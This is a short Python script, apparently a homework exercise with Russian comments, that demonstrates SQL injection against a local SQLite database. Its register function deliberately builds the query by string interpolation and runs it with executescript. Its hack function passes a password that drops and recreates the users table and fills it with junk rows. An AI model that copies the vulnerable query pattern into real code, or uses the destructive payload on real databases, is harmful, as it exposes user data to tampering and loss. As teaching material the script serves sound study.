import sqlite3


def register(username: str, password: str) -> None:
    """
    Регистрация нового пользователя.
    :param username: str - имя пользователя
    :param password: str - пароль пользователя
    """
    with sqlite3.connect('../homework.db') as conn:
        cursor = conn.cursor()
        cursor.executescript(
            f"""
            INSERT INTO table_users (username, password)
            VALUES ('{username}', '{password}');
            """
        )
        conn.commit()


def hack() -> None:
    """Взлом таблицы с помощью SQL Injection."""
    try:
        username: str = "I like"
        password: str = """
        SQL Injection'); 
        DROP TABLE table_users;
        CREATE TABLE IF NOT EXISTS table_users (id INTEGER PRIMARY KEY AUTOINCREMENT, username TEXT NOT NULL, 
        password TEXT NOT NULL); 
        INSERT INTO table_users (username, password) VALUES ('I like', 'SQL Injection'), ('I like', 'SQL Injection'),
        ('I like', 'SQL Injection'), ('I like', 'SQL Injection'), ('I like', 'SQL Injection'); -- 
        """
        register(username, password)
    except sqlite3.OperationalError:
        print()


if __name__ == '__main__':
    register('wignorbo', 'sjkadnkjasdnui31jkdwq')
    hack()
